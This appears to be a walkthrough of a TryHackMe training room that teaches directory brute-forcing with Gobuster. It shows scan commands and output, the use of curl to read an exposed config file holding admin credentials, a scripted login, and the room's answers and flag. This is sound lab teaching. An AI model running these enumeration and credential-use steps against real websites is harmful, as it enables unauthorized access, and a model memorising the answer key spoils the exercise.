# Behind Every Door — Directory Brute-forcing with Gobuster

- **Room:** Behind Every Door (`directorybruteforcing-aoc2026-x8fj2k4rqp`)
- **URL:** https://tryhackme.com/room/directorybruteforcing-aoc2026-x8fj2k4rqp
- **Difficulty:** Easy
- **Type:** Walkthrough (Advent of Cyber 2026, Day 8)
- **Tier:** Free
- **Tags:** Web, Gobuster, Directory Brute-forcing, Enumeration

## Scenario summary

McSkidy, the SOC analyst, suspects the GET Bandits will target The Wareville Gazette's website. The homepage shows only public news articles with no login link. The task is to find hidden pages that were never linked publicly, locate an exposed config file, and log into the hidden admin panel.

## Summary of flags / answers

| Task | Question | Answer |
|------|----------|--------|
| Task 2, Q1 | What do we call it when a tool automatically tries thousands of possible folder or file names on a website to find ones the developer didn't link publicly? | directory brute-forcing |
| Task 3, Q1 | What is the path of the hidden admin panel that Gobuster discovered? | `/admin` |
| Task 3, Q2 | What is the admin password disclosed in the `config.env` file? | `Gazette2026!` |
| Task 3, Q3 | What is the flag value after logging in to the admin panel's dashboard? | `THM{WEBSITE_HACKED001}` |
| Task 3, Q4 | Promo link to Enumeration & Brute Force room (not a flag) | n/a |

Task 1 Q1 ("I have successfully started my machine instance") is a completion confirmation, not a flag.

## Step-by-step walkthrough

### 1. Understand the concept — hidden folders and directory brute-forcing

A website is just folders and files on a server: `/` is `index.html`, and a link like "About Us" opens a different folder/file. Developers sometimes leave folders no page links to — an admin login, a backup folder, a leftover `.env` config file. The address still works if typed directly; nobody just labelled the door.

Trying guesses manually (`/admin`, `/login`, `/backup`...) works but is slow. **Directory brute-forcing** automates it: a tool tries thousands of common names from a wordlist in seconds and reports only the ones that return a real response instead of 404.

Two flavours matter:

- **Dictionary attack** — try likely names first from a realistic wordlist (what Gobuster does). Fast and usually enough.
- **Pure brute-force** — try every combination in order (0000, 0001, ... 9999 for a 4-digit lock). Guaranteed eventually, far slower. Save for when the dictionary comes up empty.

### 2. Confirm the homepage shows nothing

Open `http://<MACHINE_IP>/` in a browser. The Wareville Gazette homepage (news articles, search bar, section links that go nowhere useful) has no login or admin link anywhere. That absence is the point — the door exists but has no sign.

### 3. Run Gobuster — find the hidden admin folder

From Kali (the AttackBox terminal in the room), run:

```bash
gobuster dir -u http://<MACHINE_IP> -w /usr/share/wordlists/dirb/common.txt
```

- `gobuster dir` — directory enumeration mode: look for folders/files
- `-u http://<MACHINE_IP>` — target URL
- `-w /usr/share/wordlists/dirb/common.txt` — wordlist of common names to try (4,614 entries)

Verified live output on this instance:

```text
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
admin                (Status: 301) [Size: 316] [--> http://<MACHINE_IP>/admin/]
index.html           (Status: 200) [Size: 5548]
server-status        (Status: 403) [Size: 279]
```

Reading status codes:

| Code | Meaning here |
|------|--------------|
| 200 | Real page, open — visitable |
| 301 | Real folder, redirects (here `/admin` → `/admin/`) — still worth visiting |
| 403 | Exists but locked (`.htaccess`, `.htpasswd`, `server-status`) — interesting, not enterable today |
| 404 | Not reported by Gobuster (negative status) — name doesn't exist |

`/admin` (301 → `/admin/`) is the hidden door nobody linked. Visiting `http://<MACHINE_IP>/admin/` lands on the "Wareville Gazette — Staff Portal" login page (username/password form, POST to itself).

Pitfall: the first scan without an extension flag can never find files like `config.env` — it only tries bare names. That's why the next scan needs `-x`.

### 4. Run Gobuster again with the `.env` extension — find the leaked config

Developers often leave settings files (database logins, admin passwords) in public folders. Re-run with `-x env` to also try every wordlist name with `.env` appended:

```bash
gobuster dir -u http://<MACHINE_IP> -w /usr/share/wordlists/dirb/common.txt -x env
```

Verified live output (new line vs. scan 1):

```text
config.env           (Status: 200) [Size: 76]
```

200 means it's a real, openly readable file. Visit it directly — no login required:

```bash
curl http://<MACHINE_IP>/config.env
```

```text
APP_NAME=Wareville Gazette CMS
CMS_USERNAME=admin
CMS_PASSWORD=Gazette2026!
```

That discloses both the username (`admin`) and the password (`Gazette2026!`) — the key to the door found in step 3.

### 5. Log in and capture the flag

Go back to `http://<MACHINE_IP>/admin/`, log in as `admin` / `Gazette2026!`. This can also be verified headlessly (the login POST returns the dashboard directly in the response body; there is no session cookie to carry):

```bash
curl -d "username=admin&password=Gazette2026!" http://<MACHINE_IP>/admin/
```

The dashboard ("Staff Dashboard", draft articles table) shows a gold "Flag Captured" banner:

```text
THM{WEBSITE_HACKED001}
```

That is the Task 3 Q3 answer.

## Key takeaways

- "Hidden" ≠ protected. If a page/folder/config exists at a guessable path, assume it will be found. Real protection is authentication in front of sensitive pages, and never leaving `.env`/backup files in a public web root.
- Gobuster needs only a target (`-u`) and a wordlist (`-w`); `-x <ext>` adds file-extension variants that bare directory scans miss (the `config.env` find is the lesson).
- Read status codes, not just hits: 301 to `/admin/` is a live door, 403s (`.htaccess` etc.) are exists-but-locked noise, 200 files (`index.html`, `config.env`) are genuinely open.
- For defenders: a directory brute-force is a loud, recognisable burst of rapid 404s ending in a few non-404s — exactly the pattern a SOC analyst like McSkidy can alert on.

## Lessons / pitfalls

- A plain `gobuster dir` scan will never surface `config.env`; remember `-x env` (or check extensions generally) when hunting files rather than folders.
- Login here is stateless in the response: the POST to `/admin/` returns the authenticated dashboard HTML directly, so no cookie jar is needed to verify — but following the redirect/session steps as the room intends (browser → `/admin/` → login form) is the intended path.
- The room's example terminal output uses the placeholder IPs from the author's instance; sizes/statuses match live results here (only minor size-byte differences from the room's sample).
